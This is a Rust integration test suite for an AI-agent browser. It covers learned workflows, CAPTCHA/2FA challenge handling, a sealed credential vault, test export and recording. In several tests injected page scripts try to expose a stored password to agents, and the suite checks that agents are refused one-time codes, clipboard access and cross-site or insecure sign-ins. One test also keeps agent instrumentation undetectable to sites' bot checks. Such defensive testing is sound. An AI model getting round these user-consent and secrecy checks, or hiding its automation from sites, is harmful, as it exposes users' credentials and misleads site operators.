    assert_eq!(steps[0]["params"], json!({"match": "{match}"}), "{learned}");
    assert_eq!(steps[1]["kind"], "open", "{learned}");
    assert_eq!(
        steps[1]["url"],
        format!("{{{}}}", steps[0]["into"].as_str().unwrap()),
        "{learned}"
    );
    assert_eq!(steps[3]["text"], "{user}", "{learned}");
    a.ok("workflow.save", learned["draft"].clone());
    let r = a.ok(
        "workflow.run",
        json!({"name": "chained", "params": {"match": "first", "user": "again"}}),
    );
    assert_eq!(r["status"], "done", "{r}");
    let url = a.ok("page.list", json!({}))["pages"]
        .as_array()
        .unwrap()
        .iter()
        .find(|q| q["page"] == r["page"])
        .unwrap()["url"]
        .clone();
    assert!(
        url.as_str().unwrap().contains("from=first"),
        "the inner workflow ran with the new input: {url}"
    );
    // Set aside and repaired: v1 works, v2 looks for a button the page doesn't have. After three divergences in a
    // row new runs use v1. A run of v2 that diverged is then finished by hand, and `learn` with `base` keeps v2's
    // steps before the one that diverged and puts the hand-done step in its place.
    let repairable = |next: &str| {
        json!({"name": "repairable", "scope": {"origin": "127.0.0.1"}, "params": ["user", "plan"], "steps": [
            {"kind": "open", "url": fx.url("/wf/signup")},
            {"kind": "find", "into": "user_field", "role": "textbox", "name": "Username"},
            {"kind": "act", "action": "type", "target": "user_field", "text": "{user}"},
            {"kind": "find", "into": "plan_field", "role": "combobox", "name": "Plan"},
            {"kind": "act", "action": "select", "target": "plan_field", "text": "{plan}"},
            {"kind": "find", "into": "terms", "role": "checkbox", "name": "I accept the terms"},
            {"kind": "act", "action": "check", "target": "terms"},
            {"kind": "find", "into": "next", "role": "button", "name": next},
            {"kind": "act", "action": "click", "target": "next"},
            {"kind": "wait", "text": "Check your email", "timeout_ms": 3000},
            {"kind": "result", "value": "ok"},
        ]})
    };
    a.ok("workflow.save", repairable("Next"));
    a.ok("workflow.save", repairable("Continue"));
    let run = |a: &mut Agent| {
        a.ok(
            "workflow.run",
            json!({"name": "repairable", "params": {"user": "rep", "plan": "Pro"}}),
        )
    };
    for _ in 0..3 {
        let r = run(&mut a);
        assert_eq!(
            (r["status"].as_str(), r["state"]["version"].as_u64()),
            (Some("diverged"), Some(2)),
            "{r}"
        );
    }
    let listed = a.ok("workflow.list", json!({}))["workflows"].clone();
    let info = listed
        .as_array()
        .unwrap()
        .iter()
        .find(|w| w["name"] == "repairable")
        .unwrap()
        .clone();
    assert_eq!(
        (info["set_aside"].clone(), info["version_in_use"].clone()),
        (json!(true), json!(1)),
        "{info}"
    );
    let r = run(&mut a);
    assert_eq!(
        r["status"], "done",
        "the version before the one set aside: {r}"
    );
    // Repair: run v2 itself (resume isn't needed: a fresh run of a pinned version isn't a feature, so save it
    // again as the newest and run it once).
    a.ok("workflow.save", repairable("Continue"));
    let r = run(&mut a);
    assert_eq!(
        (r["status"].as_str(), r["step"].as_u64()),
        (Some("diverged"), Some(7)),
        "{r}"
    );
    let page = r["state"]["page"].clone();
    let tree = a.ok("tree.view", json!({"page": page}));
    let next = node(&tree, "button", "Next")["ref"].clone();
    a.ok("act.click", json!({"page": page, "target": {"ref": next}}));
    let repaired = a.ok(
        "workflow.learn",
        json!({"name": "repairable", "page": page, "base": "repairable", "inputs": {"user": "rep", "plan": "Pro"}}),
    );
    let steps = repaired["draft"]["steps"].as_array().unwrap();
    // The hand-made part ends with v2's click: v2's `wait` after it still fits and is kept.
    assert_eq!(steps.len(), 11, "{repaired}");
    assert_eq!(steps[6]["action"], "check", "{repaired}");
    assert_eq!(
        (steps[7]["kind"].clone(), steps[7]["name"].clone()),
        (json!("find"), json!("Next")),
        "{repaired}"
    );
    assert_eq!(steps[8]["action"], "click", "{repaired}");
    assert_eq!(steps[9]["kind"], "wait", "{repaired}");
    assert_eq!(
        steps[10],
        json!({"kind": "result", "value": "ok"}),
        "{repaired}"
    );
    assert!(
        repaired["notes"]
            .to_string()
            .contains("its 4 remaining steps"),
        "{repaired}"
    );
    a.ok("workflow.save", repaired["draft"].clone());
    let r = a.ok(
        "workflow.run",
        json!({"name": "repairable", "params": {"user": "rep2", "plan": "Free"}, "allow_side_effects": true}),
    );
    assert_eq!(r["status"], "done", "{r}");
    // A workflow that pauses can't be run from another.
    a.ok(
        "workflow.save",
        json!({"name": "asks", "scope": {"origin": "127.0.0.1"}, "steps": [
            {"kind": "input", "into": "x", "question": "?"}, {"kind": "result", "value": "{x}"}]}),
    );
    a.ok(
        "workflow.save",
        json!({"name": "outer", "scope": {"origin": "127.0.0.1"}, "steps": [
            {"kind": "run", "workflow": "asks", "into": "y"}, {"kind": "result", "value": "{y}"}]}),
    );
    assert_eq!(
        a.call("workflow.run", json!({"name": "outer"})),
        Err("invalid_request".into())
    );

    // Two runs of the same task with another value: learning the second against the saved first makes the value a
    // parameter (only the part of the URL that differs).
    let learn_on = |a: &mut Agent, title: &str| {
        let p = a.ok(
            "page.open",
            json!({"url": fx.url(&format!("/page?title={title}"))}),
        )["page"]
            .clone();
        let tree = a.ok("tree.view", json!({"page": p}));
        let next = node(&tree, "link", "next")["ref"].clone();
        a.ok("act.click", json!({"page": p, "target": {"ref": next}}));
        a.ok("workflow.learn", json!({"name": "two-runs", "page": p}))
    };
    let first = learn_on(&mut a, "Alpha");
    a.ok("workflow.save", first["draft"].clone());
    let second = learn_on(&mut a, "Beta");
    assert_eq!(
        second["draft"]["steps"][0]["url"],
        fx.url("/page?title={title}"),
        "{second}"
    );
    assert!(
        second["draft"]["params"].to_string().contains("title"),
        "{second}"
    );
    assert!(second["notes"].to_string().contains("Alpha"), "{second}");

    // The user sees what agents learned for this site in the site panel, and deletes one there.
    let texts = app.call(Command::SitePanel { press: None }).to_string();
    assert!(
        texts.contains("Workflows agents learned here")
            && texts.contains("outer — signup-agent")
            && texts.contains("changes things"),
        "{texts}"
    );
    // Its steps open in the panel's place (no sheet), one numbered row each, an address without its query, and a
    // button that closes them.
    app.call(Command::SitePanel {
        press: Some("Steps".into()),
    });
    let mut steps = String::new();
    for _ in 0..50 {
        steps = app.call(Command::SitePanelTexts).to_string();
        if steps.contains("Done") {
            break;
        }
        std::thread::sleep(Duration::from_millis(100));
    }
    assert!(
        steps.contains("Done") && steps.contains("\"1\"") && !steps.contains("Delete"),
        "{steps}"
    );
    assert!(!steps.contains("?title="), "a query shown: {steps}");
    assert_eq!(app.call(Command::HasSheet), json!(false));

    let before = a.ok("workflow.list", json!({}))["workflows"]
        .as_array()
        .unwrap()
        .len();
    app.call(Command::SitePanel {
        press: Some("Delete".into()),
    });
    let after = a.ok("workflow.list", json!({}))["workflows"]
        .as_array()
        .unwrap()
        .len();
    assert_eq!(after, before - 1);
    app.quit();
}

/// IT-241: CAPTCHA / 2FA checks go to a challenge handler (never solved by Purowser). A bot-check interstitial on an
/// agent's page is detected; the handler hears `challenge.detected` and may act on that page, while the page's agent
/// is told `challenge_pending`; `challenge.done` ends it and the agent hears so. Without a handler, a one-time code
/// field is reported to the page's agent and nothing waits.
#[test]
#[ignore]
fn it241_challenges() {
    use serde_json::json;
    let fx = Fixtures::start();
    let mut app = App::launch(&["--control", &fx.url("/page?title=Human")]);
    app.wait(None, "finished", 0);
    let mut owner = Agent::connect(app.profile());
    let owner_id =
        owner.ok("hello", json!({"protocol": "0.1", "token": "chal-owner"}))["agent"]["id"].clone();
    let mut handler = Agent::connect(app.profile());
    let handler_id =
        handler.ok("hello", json!({"protocol": "0.1", "token": "chal-handler"}))["agent"]["id"]
            .clone();
    handler.ok("challenge.handle", json!({}));
    // The first of `kind` among `a`'s events after `since`, waiting up to 8 s.
    let event = |a: &mut Agent, since: &Value, kind: &str| -> Value {
        let mut since = since.clone();
        for _ in 0..16 {
            let got = a.ok("events.poll", json!({"since": since, "timeout_ms": 500}));
            if let Some(e) = got["events"]
                .as_array()
                .unwrap()
                .iter()
                .find(|e| e["kind"] == kind)
            {
                return e.clone();
            }
            since = got["next"].clone();
        }
        panic!("no {kind} event");
    };

    let h_since = handler.ok("events.poll", json!({}))["next"].clone();
    let o_since = owner.ok("events.poll", json!({}))["next"].clone();
    let p = owner.ok(
        "page.open",
        json!({"url": fx.url("/challenge/interstitial")}),
    )["page"]
        .clone();
    let detected = event(&mut handler, &h_since, "challenge.detected");
    assert_eq!(detected["page"], p);
    assert_eq!(
        (
            detected["data"]["kind"].clone(),
            detected["data"]["provider"].clone()
        ),
        (json!("captcha"), json!("cloudflare")),
        "{detected}"
    );
    assert_eq!(detected["data"]["owner"], owner_id);
    let mine = event(&mut owner, &o_since, "challenge.detected");
    assert_eq!(mine["data"]["handler"], handler_id, "{mine}");

    // The page's agent reads but waits; the handler acts on the page.
    let tree = owner.ok("tree.view", json!({"page": p}));
    assert_eq!(tree["challenge"]["handler"], handler_id, "{tree}");
    let verify = node(&tree, "button", "Verify")["ref"].clone();
    assert_eq!(
        owner.call("act.click", json!({"page": p, "target": {"ref": verify}})),
        Err("challenge_pending".into())
    );
    let seen = handler.ok("tree.view", json!({"page": p}));
    let verify = node(&seen, "button", "Verify")["ref"].clone();
    let o_since = owner.ok("events.poll", json!({}))["next"].clone();
    handler.ok("act.click", json!({"page": p, "target": {"ref": verify}}));
    handler.ok("challenge.done", json!({"page": p, "solved": true}));
    let done = event(&mut owner, &o_since, "challenge.done");
    assert_eq!(
        (done["data"]["solved"].clone(), done["data"]["by"].clone()),
        (json!(true), handler_id.clone())
    );
    // Back to the page's agent alone.
    assert_eq!(
        handler.call("tree.view", json!({"page": p})),
        Err("forbidden".into())
    );
    let text = owner.ok("tree.read", json!({"page": p}))["text"].clone();
    assert!(text.as_str().unwrap().contains("Passed"), "{text}");

    // Without a handler: reported to the page's agent, nothing waits; it ends the check itself.
    handler.ok("challenge.handle", json!({"enabled": false}));
    let o_since = owner.ok("events.poll", json!({}))["next"].clone();
    let q = owner.ok("page.open", json!({"url": fx.url("/challenge/code")}))["page"].clone();
    let code = event(&mut owner, &o_since, "challenge.detected");
    assert_eq!(code["data"]["kind"], "two_factor", "{code}");
    assert!(code["data"].get("handler").is_none(), "{code}");
    let tree = owner.ok("tree.view", json!({"page": q}));
    let otp = node(&tree, "textbox", "Verification code")["ref"].clone();
    // A one-time code is the user's to type (`card-and-code-fields`, refused by default): the agent can't.
    assert_eq!(
        owner.call(
            "act.type",
            json!({"page": q, "target": {"ref": otp}, "text": "123456"}),
        ),
        Err("forbidden".into())
    );
    assert_eq!(
        owner.ok("challenge.list", json!({}))["challenges"]
            .as_array()
            .unwrap()
            .len(),
        1
    );
    owner.ok("challenge.done", json!({"page": q, "solved": false}));
    assert_eq!(
        owner.ok("challenge.list", json!({}))["challenges"],
        json!([])
    );
    app.quit();
}

/// IT-242: the credential vault (D-41, as amended). A sign-in in the agents' shared vault (its password sealed
/// with the profile's key) is typed by the browser for an agent the user allows, on a page of that site only. The first
/// use asks the user and is remembered. The password never shows in what the agent gets: results, the tree, the
/// journal. An agent's own vault: only it sees, fills or removes its sign-ins, with no grant; a record whose owner is
/// edited in the file doesn't open. Headless, an own sign-in fills with no grant and a shared one needs one.
#[test]
#[ignore]
fn it242_credential_vault() {
    use serde_json::json;
    let fx = Fixtures::start();
    // A made-up host over plain http (through the proxy): not a secure page.
    let plain = format!("fixture.test:{}", fx.port());
    let hosts = format!("{plain}=127.0.0.1:{}", fx.port());
    let mut app = App::launch_env(
        &["--control", &fx.url("/page?title=Human")],
        &[("PUROWSER_NET_HOSTS", &hosts)],
    );
    app.wait(None, "finished", 0);
    let path = app.profile().to_path_buf();
    let mut a = Agent::connect(&path);
    a.ok("hello", json!({"protocol": "0.1", "token": "signer"}));
    let canary = "PW_CANARY_signin_31";
    // Changing the user's saved sign-ins asks them (in their browser): `allow` presses the bar's button,
    // otherwise its "Deny".
    let vault_path = path.clone();
    let with_user =
        |app: &mut App, token: &str, method: &str, params: Value, bar: &str, allow: bool| {
            let (path, token, method) = (vault_path.clone(), token.to_string(), method.to_string());
            let call = std::thread::spawn(move || {
                let mut c = Agent::connect(&path);
                c.ok("hello", json!({"protocol": "0.1", "token": token}));
                c.call(&method, params)
            });
            let bar = bar.to_string();
            app.until("the user is asked", move |s| {
                s["windows"][0]["agent_bar"]
                    .as_str()
                    .is_some_and(|t| t.contains(&bar))
            });
            app.call(Command::Click {
                control: if allow {
                    "agent_bar"
                } else {
                    "agent_bar_secondary"
                }
                .into(),
            });
            call.join().unwrap()
        };
    with_user(
        &mut app,
        "signer",
        "credential.add",
        json!({"site": "127.0.0.1", "username": "ada", "password": canary, "shared": true}),
        "asks to save a sign-in for 127.0.0.1 that every agent may see",
        true,
    )
    .expect("saved with the user's yes");
    let vault =
        std::fs::read_to_string(app.profile().join("credentials.json")).expect("the vault's file");
    assert!(
        vault.contains("\"sealed\""),
        "the password is sealed in its record"
    );
    assert!(!vault.contains(canary), "never in plain text");
    // Another agent can't remove it without the user: declined, it stays.
    assert_eq!(
        with_user(
            &mut app,
            "intruder",
            "credential.remove",
            json!({"site": "127.0.0.1", "username": "ada", "shared": true}),
            "asks to remove a saved sign-in for 127.0.0.1 that every agent may see",
            false,
        ),
        Err("forbidden".into())
    );
    // Every agent sees the shared vault; using it waits for the user's leave.
    assert_eq!(
        a.ok("credential.list", json!({}))["credentials"],
        json!([{"site": "127.0.0.1", "username": "ada", "granted": false, "vault": "agents"}])
    );

    let p = a.ok("page.open", json!({"url": fx.url("/login")}))["page"].clone();
    let tree = a.ok("tree.view", json!({"page": p}));
    let (user, pass, go) = (
        node(&tree, "textbox", "Username")["ref"].clone(),
        node(&tree, "textbox", "Password")["ref"].clone(),
        node(&tree, "button", "Sign in")["ref"].clone(),
    );
    // The first use asks the user.
    let (pp, uu) = (p.clone(), user.clone());
    let asked = std::thread::spawn(move || {
        let mut c = Agent::connect(&path);
        c.ok("hello", json!({"protocol": "0.1", "token": "signer"}));
        c.call(
            "act.fill_credential",
            json!({"page": pp, "target": {"ref": uu}, "field": "username", "timeout_ms": 30_000}),
        )
    });
    app.until("sign-in request", |s| {
        s["windows"][0]["agent_bar"]
            .as_str()
            .is_some_and(|t| t.contains("asks to sign in to 127.0.0.1"))
    });
    app.call(Command::Click {
        control: "agent_bar".into(),
    });
    asked.join().unwrap().expect("allowed");
    // Remembered: the password goes in without asking.
    let filled = a.ok(
        "act.fill_credential",
        json!({"page": p, "target": {"ref": pass}, "field": "password"}),
    );
    a.ok("act.click", json!({"page": p, "target": {"ref": go}}));
    let text = a.ok("tree.read", json!({"page": p}))["text"].clone();
    assert!(
        text.as_str().unwrap().contains("Signed in as ada"),
        "{text}"
    );
    let seen = format!(
        "{filled}{}{}{}",
        a.ok("tree.view", json!({"page": p})),
        a.ok("journal.query", json!({"page": p})),
        a.ok("credential.list", json!({}))
    );
    assert!(!seen.contains(canary), "the password leaked: {seen}");
    assert_eq!(
        a.ok("credential.list", json!({}))["credentials"][0]["granted"],
        true
    );
    // Only into a password field: a text box would show it.
    assert_eq!(
        a.call(
            "act.fill_credential",
            json!({"page": p, "target": {"ref": user}, "field": "password"})
        ),
        Err("not_actionable".into())
    );
    // The site turning the field into a text box ("show password") still shows agents nothing.
    let agent_tab = app.state()["windows"][0]["tabs"]
        .as_array()
        .unwrap()
        .iter()
        .find(|t| t["owner"] == "agent:signer")
        .expect("the agent's tab")["id"]
        .as_u64()
        .unwrap();
    app.call(Command::Eval {
        tab: Some(agent_tab),
        js: "document.getElementById('pw').type = 'text'; 1".into(),
    });
    let seen = format!(
        "{}{}",
        a.ok("tree.view", json!({"page": p})),
        a.ok("tree.read", json!({"page": p}))
    );
    assert!(
        !seen.contains(canary),
        "shown after the type changed: {seen}"
    );
    // Nor when the site swaps the field for a new text box, or copies the value into the page's text.
    app.call(Command::Eval {
        tab: Some(agent_tab),
        js: "const o = document.getElementById('pw'); const n = document.createElement('input'); n.value = o.value; \
             o.replaceWith(n); document.body.insertAdjacentHTML('beforeend', '<p id=copy></p>'); \
             document.getElementById('copy').textContent = n.value; 1"
            .into(),
    });
    let seen = format!(
        "{}{}",
        a.ok("tree.view", json!({"page": p})),
        a.ok("tree.read", json!({"page": p}))
    );
    assert!(
        !seen.contains(canary),
        "shown after the field was swapped: {seen}"
    );
    // ⌘V would paste the user's clipboard: refused without their leave.
    assert_eq!(
        a.call("act.press", json!({"page": p, "key": "Meta+v"})),
        Err("forbidden".into())
    );

    // Never on another site: the same form on another host.
    let other = a.ok(
        "page.open",
        json!({"url": fx.url("/login").replace("127.0.0.1", "localhost")}),
    )["page"]
        .clone();
    let tree = a.ok("tree.view", json!({"page": other}));
    let pass = node(&tree, "textbox", "Password")["ref"].clone();
    assert_eq!(
        a.call(
            "act.fill_credential",
            json!({"page": other, "target": {"ref": pass}, "field": "password", "site": "127.0.0.1"})
        ),
        Err("forbidden".into())
    );
    // Never typed over plain http: a sign-in saved for the made-up host (the agent's own: saved without a question,
    // and no grant to wait for) isn't typed on its http page.
    a.ok(
        "credential.add",
        json!({"site": "fixture.test", "username": "ada", "password": canary}),
    );
    let insecure =
        a.ok("page.open", json!({"url": format!("http://{plain}/login")}))["page"].clone();
    let tree = a.ok("tree.view", json!({"page": insecure}));
    let pass = node(&tree, "textbox", "Password")["ref"].clone();
    // Refused at once: nobody is asked to allow a sign-in that would go over http.
    assert_eq!(
        a.call(
            "act.fill_credential",
            json!({"page": insecure, "target": {"ref": pass}, "field": "password"})
        ),
        Err("forbidden".into())
    );
    assert!(
        a.last_error["message"]
            .as_str()
            .is_some_and(|m| m.contains("isn't secure")),
        "{}",
        a.last_error
    );
    a.ok(
        "credential.remove",
        json!({"site": "fixture.test", "username": "ada"}),
    );
    with_user(
        &mut app,
        "signer",
        "credential.remove",
        json!({"site": "127.0.0.1", "username": "ada", "shared": true}),
        "asks to remove a saved sign-in for 127.0.0.1 that every agent may see",
        true,
    )
    .expect("removed with the user's yes");
    assert_eq!(a.ok("credential.list", json!({}))["credentials"], json!([]));
    // The history has both changes, never the password.
    let journal = a.ok("journal.query", json!({})).to_string();
    assert!(journal.contains("credential.saved") && journal.contains("credential.removed"));
    assert!(!journal.contains(canary));

    // Each agent's own vault, saved without a question (`own-sign-ins` is `allow` by default, D-42).
    // The login page takes only the canary (the shared sign-in of it is gone by now).
    let own = canary;
    let profile = app.profile().to_path_buf();
    let mut claude = Agent::connect(&profile);
    claude.ok("hello", json!({"protocol": "0.1", "token": "claude"}));
    let mut codex = Agent::connect(&profile);
    codex.ok("hello", json!({"protocol": "0.1", "token": "codex"}));
    claude.ok(
        "credential.add",
        json!({"site": "127.0.0.1", "username": "mine", "password": own}),
    );
    assert_eq!(
        claude.ok("credential.list", json!({}))["credentials"],
        json!([{"site": "127.0.0.1", "username": "mine", "granted": true, "vault": "own"}])
    );
    // Another agent doesn't see it, can't fill it, and can't remove it (nobody is even asked).
    assert_eq!(
        codex.ok("credential.list", json!({}))["credentials"],
        json!([])
    );
    assert_eq!(
        codex.call(
            "credential.remove",
            json!({"site": "127.0.0.1", "username": "mine"})
        ),
        Err("invalid_request".into())
    );
    let login = |c: &mut Agent| {
        let p = c.ok("page.open", json!({"url": fx.url("/login")}))["page"].clone();
        let tree = c.ok("tree.view", json!({"page": p}));
        let refs = (
            node(&tree, "textbox", "Username")["ref"].clone(),
            node(&tree, "textbox", "Password")["ref"].clone(),
            node(&tree, "button", "Sign in")["ref"].clone(),
        );
        (p, refs)
    };
    let (cp, (_, cpass, _)) = login(&mut codex);
    assert_eq!(
        codex.call(
            "act.fill_credential",
            json!({"page": cp, "target": {"ref": cpass}, "field": "password", "username": "mine"})
        ),
        Err("invalid_request".into())
    );
    // Its owner fills it with no question: claude has no grant for this site.
    let (mp, (muser, mpass, mgo)) = login(&mut claude);
    claude.ok(
        "act.fill_credential",
        json!({"page": mp, "target": {"ref": muser}, "field": "username"}),
    );
    let filled = claude.ok(
        "act.fill_credential",
        json!({"page": mp, "target": {"ref": mpass}, "field": "password"}),
    );
    claude.ok("act.click", json!({"page": mp, "target": {"ref": mgo}}));
    let text = claude.ok("tree.read", json!({"page": mp}))["text"].clone();
    assert!(
        text.as_str().unwrap().contains("Signed in as mine"),
        "{text}"
    );
    let seen = format!(
        "{filled}{}{}",
        claude.ok("tree.view", json!({"page": mp})),
        claude.ok("journal.query", json!({"page": mp}))
    );
    assert!(!seen.contains(own), "the password leaked: {seen}");
    // The owner is sealed with the password: moved to another agent in the file, the record doesn't open.
    let file = profile.join("credentials.json");
    let before = std::fs::read_to_string(&file).unwrap();
    let moved = before.replace("\"owner\": \"claude\"", "\"owner\": \"codex\"");
    assert_ne!(before, moved, "the record names its owner");
    std::fs::write(&file, moved).unwrap();
    assert_eq!(
        codex.call(
            "act.fill_credential",
            json!({"page": cp, "target": {"ref": cpass}, "field": "password", "username": "mine"})
        ),
        Err("engine_crashed".into())
    );
    assert!(
        codex.last_error["message"]
            .as_str()
            .is_some_and(|m| m.contains("damaged")),
        "{}",
        codex.last_error
    );
    drop((claude, codex));
    app.quit();

    // Headless: an own sign-in fills with no grant; a shared one needs `pw credential-grant`.
    let mut host = App::launch(&["--headless", &fx.url("/login")]);
    host.wait(None, "finished", 0);
    let mut h = Agent::connect(host.profile());
    h.ok("hello", json!({"protocol": "0.1", "token": "solo"}));
    h.ok(
        "credential.add",
        json!({"site": "127.0.0.1", "username": "solo", "password": own}),
    );
    h.ok(
        "credential.add",
        json!({"site": "127.0.0.1", "username": "team", "password": own, "shared": true}),
    );
    assert_eq!(
        h.ok("credential.list", json!({}))["credentials"],
        json!([
            {"site": "127.0.0.1", "username": "solo", "granted": true, "vault": "own"},
            {"site": "127.0.0.1", "username": "team", "granted": false, "vault": "agents"}
        ])
    );
    let (hp, (_, hpass, _)) = login(&mut h);
    h.ok(
        "act.fill_credential",
        json!({"page": hp, "target": {"ref": hpass}, "field": "password", "username": "solo"}),
    );
    assert_eq!(
        h.call(
            "act.fill_credential",
            json!({"page": hp, "target": {"ref": hpass}, "field": "password", "username": "team"})
        ),
        Err("forbidden".into())
    );
    drop(h);
    host.quit();
}

/// IT-243: test generation. What an agent did on a page is exported from the journal as a test that does it
/// again: a `script.run` program and a pytest test (Python SDK, `purowser_session`). Both re-run green on the fixture.
/// Typed text that is no input becomes a parameter given at run time.
#[test]
#[ignore]
fn it243_journal_export() {
    use serde_json::json;
    let fx = Fixtures::start();
    let mut app = App::launch(&["--control", &fx.url("/page?title=Human")]);
    app.wait(None, "finished", 0);
    let mut a = Agent::connect(app.profile());
    a.ok("hello", json!({"protocol": "0.1", "token": "recorder"}));
    let p = a.ok("page.open", json!({"url": fx.url("/wf/signup")}))["page"].clone();
    let at = |a: &mut Agent, role: &str, name: &str| {
        let tree = a.ok("tree.view", json!({"page": p}));
        node(&tree, role, name)["ref"].clone()
    };
    let r = at(&mut a, "textbox", "Username");
    a.ok(
        "act.type",
        json!({"page": p, "target": {"ref": r}, "text": "exported"}),
    );
    let r = at(&mut a, "combobox", "Plan");
    a.ok(
        "act.select",
        json!({"page": p, "target": {"ref": r}, "label": "Pro"}),
    );
    let r = at(&mut a, "checkbox", "I accept the terms");
    a.ok("act.check", json!({"page": p, "target": {"ref": r}}));
    let r = at(&mut a, "button", "Next");
    a.ok("act.click", json!({"page": p, "target": {"ref": r}}));
    let r = at(&mut a, "textbox", "Code");
    a.ok(
        "act.type",
        json!({"page": p, "target": {"ref": r}, "text": "482913"}),
    );
    let r = at(&mut a, "button", "Verify");
    a.ok("act.click", json!({"page": p, "target": {"ref": r}}));
    let inputs = json!({"user": "exported", "plan": "Pro"});

    // A script: re-run in the same browser, with the code given as a parameter.
    let js = a.ok(
        "journal.export",
        json!({"page": p, "format": "js", "name": "signup", "inputs": inputs}),
    );
    let code = js["code"].as_str().unwrap();
    assert!(
        !code.contains("482913"),
        "typed text that is no input isn't in the test: {code}"
    );
    assert!(
        js["notes"].to_string().contains("`code_text` has no value"),
        "{js}"
    );
    let missing = a.call("script.run", json!({"source": code, "args": {}}));
    assert_eq!(
        missing,
        Err("script_failed".into()),
        "a missing parameter fails the test"
    );
    let ran = a.ok(
        "script.run",
        json!({"source": code, "args": {"user": "again", "code_text": "482913"}}),
    );
    assert_eq!(ran["result"], "passed", "{ran}");

    // A pytest test: run by pytest against a fresh headless Purowser (needs `uv`; skipped without it).
    let py = a.ok(
        "journal.export",
        json!({"page": p, "format": "pytest", "name": "signup", "inputs": inputs}),
    )["code"]
        .as_str()
        .unwrap()
        .to_string();
    assert!(py.contains("def test_signup(purowser_session):"), "{py}");
    let dir = tempfile::tempdir().unwrap();
    std::fs::write(dir.path().join("test_signup.py"), &py).unwrap();
    let sdk = std::path::Path::new(env!("CARGO_MANIFEST_DIR")).join("../../sdk/python");
    match std::process::Command::new("uv")
        .args([
            "run",
            "--no-project",
            "--with",
            "pytest",
            "python",
            "-m",
            "pytest",
            "-q",
            "-p",
            "purowser.pytest_plugin",
        ])
        .arg(dir.path().join("test_signup.py"))
        .env("PYTHONPATH", &sdk)
        .env("PUROWSER_APP", pw_stress::app::bundle_path().unwrap())
        .env("PW_PARAM_CODE_TEXT", "482913")
        .output()
    {
        Ok(out) => assert!(
            out.status.success(),
            "pytest failed:\n{}\n{}",
            String::from_utf8_lossy(&out.stdout),
            String::from_utf8_lossy(&out.stderr)
        ),
        Err(e) => eprintln!("IT-243: pytest part skipped ({e})"),
    }
    app.quit();
}

/// IT-244: recording mode. The user records what they do in their own tab (File → Record Actions in This
/// Tab), and the recording is exported as a test: it re-runs green as an agent's script. What they typed becomes
/// parameters with those values; a password's value is never recorded.
#[test]
#[ignore]
fn it244_recording() {
    use serde_json::json;
    let fx = Fixtures::start();
    let mut app = App::launch(&["--control", &fx.url("/wf/signup")]);
    app.wait(None, "finished", 0);
    let menu = |app: &mut App, selector: &str| {
        app.call(Command::MenuAction {
            selector: selector.into(),
        })
    };
    let typed = |app: &mut App, id: &str, value: &str| {
        app.eval(&format!(
            "(() => {{ const el = document.getElementById('{id}'); el.value = '{value}'; \
             el.dispatchEvent(new Event('change', {{ bubbles: true }})); return 'ok'; }})()"
        ))
    };
    // A native click reaches the page a moment after the hook returns: the next step waits for it, as a person
    // would.
    let click = |app: &mut App, selector: &str| {
        let r = app.call(Command::ClickPage {
            selector: selector.into(),
            modifiers: None,
        });
        std::thread::sleep(Duration::from_millis(300));
        r
    };
    menu(&mut app, "toggleRecording:");
    std::thread::sleep(Duration::from_millis(300));
    typed(&mut app, "u", "human");
    typed(&mut app, "plan", "Premium");
    click(&mut app, "#t");
    click(&mut app, "#next");
    typed(&mut app, "c", "482913");
    click(&mut app, "#verify");
    std::thread::sleep(Duration::from_millis(300));
    menu(&mut app, "toggleRecording:");
    std::thread::sleep(Duration::from_millis(500));
    let exported = app.call(Command::ExportRecording {
        format: "js".into(),
        name: "recorded signup".into(),
    });
    let code = exported["code"].as_str().unwrap().to_string();
    assert!(
        code.contains(r#"find(page, "textbox", "Username""#),
        "{code}"
    );
    assert!(code.contains(r#""username_text": "human""#), "{code}");
    assert!(code.contains(r#"page.select(plan_combobox"#), "{code}");
    assert_eq!(exported["heading"], "Sign up", "{exported}");

    // Re-run as an agent's script, with another username.
    let mut a = Agent::connect(app.profile());
    a.ok("hello", json!({"protocol": "0.1", "token": "replayer"}));
    let ran = a.ok(
        "script.run",
        json!({"source": code, "args": {"username_text": "replayed"}}),
    );
    assert_eq!(ran["result"], "passed", "{ran}");

    // A password is recorded as a parameter without its value.
    app.call(Command::Navigate {
        text: fx.url("/login"),
    });
    app.wait(None, "finished", 0);
    menu(&mut app, "toggleRecording:");
    std::thread::sleep(Duration::from_millis(300));
    typed(&mut app, "u", "ada");
    app.eval("(() => { const p = document.getElementById('pw'); p.value = 'PW_CANARY_recorded_pw'; p.dispatchEvent(new Event('change', { bubbles: true })); return 'ok'; })()");
    click(&mut app, "#go");
    std::thread::sleep(Duration::from_millis(300));
    menu(&mut app, "toggleRecording:");
    let exported = app.call(Command::ExportRecording {
        format: "pytest".into(),
        name: "login".into(),
    });
    let all = exported.to_string();
    assert!(
        !all.contains("PW_CANARY_recorded_pw"),
        "the password was recorded: {all}"
    );
    assert!(
        all.contains(r#"\"password_text\": os.environ.get(\"PW_PARAM_PASSWORD_TEXT\", \"\")"#),
        "{all}"
    );
    app.quit();
}

/// IT-245: what an agent's presence changes in a page's JS world. The `/detect`
/// fixture fingerprints it the ways sites look for instrumentation; each mode's fingerprint must equal a human
/// tab's. Modes: an agent's tab, the Web Inspector attached (D-40) with its defaults and with the console and
/// debugger agents off, and observe mode's hooks, which must also report what `/observe` does. The
/// inspector's defaults pause the page at a `debugger` statement: reported only, Purowser never attaches so. A page
/// watched with `net.watch` (D-47), after a cross-site navigation, must equal an unwatched tab on the same page.
#[test]
#[ignore]
fn it245_page_world_stays_clean() {
    use serde_json::json;
    let fx = Fixtures::start();
    // The HTTPS fixture serves `/detect` too, on hosts the proxy only tunnels: a watched page (D-47).
    let tls = pw_stress::tls_fixture::TlsFixture::start();
    let hosts = format!(
        "fixture.test:443=127.0.0.1:{p},other.test:443=127.0.0.1:{p}",
        p = tls.port()
    );
    let roots = tls.ca_file().display().to_string();
    let profile = tempfile::tempdir().unwrap();
    std::fs::write(profile.path().join("network-contents"), b"").unwrap();
    let mut app = App::launch_env_in(
        profile,
        &["--control", &fx.url("/detect")],
        &[
            ("PUROWSER_NET_HOSTS", &hosts),
            ("PUROWSER_TEST_PAGE_ROOTS", &roots),
        ],
    );
    app.wait(None, "finished", 0);
    let parse = |text: &str| -> Value {
        let line = text
            .lines()
            .find(|l| l.trim_start().starts_with('{'))
            .unwrap_or("{}");
        serde_json::from_str(line.trim()).unwrap_or(Value::Null)
    };
    // The human tab: clicked as a person would, read back from the page.
    app.call(Command::ClickPage {
        selector: "#run".into(),
        modifiers: None,
    });
    std::thread::sleep(Duration::from_millis(500));
    let raw = app.eval("document.getElementById('out').textContent");
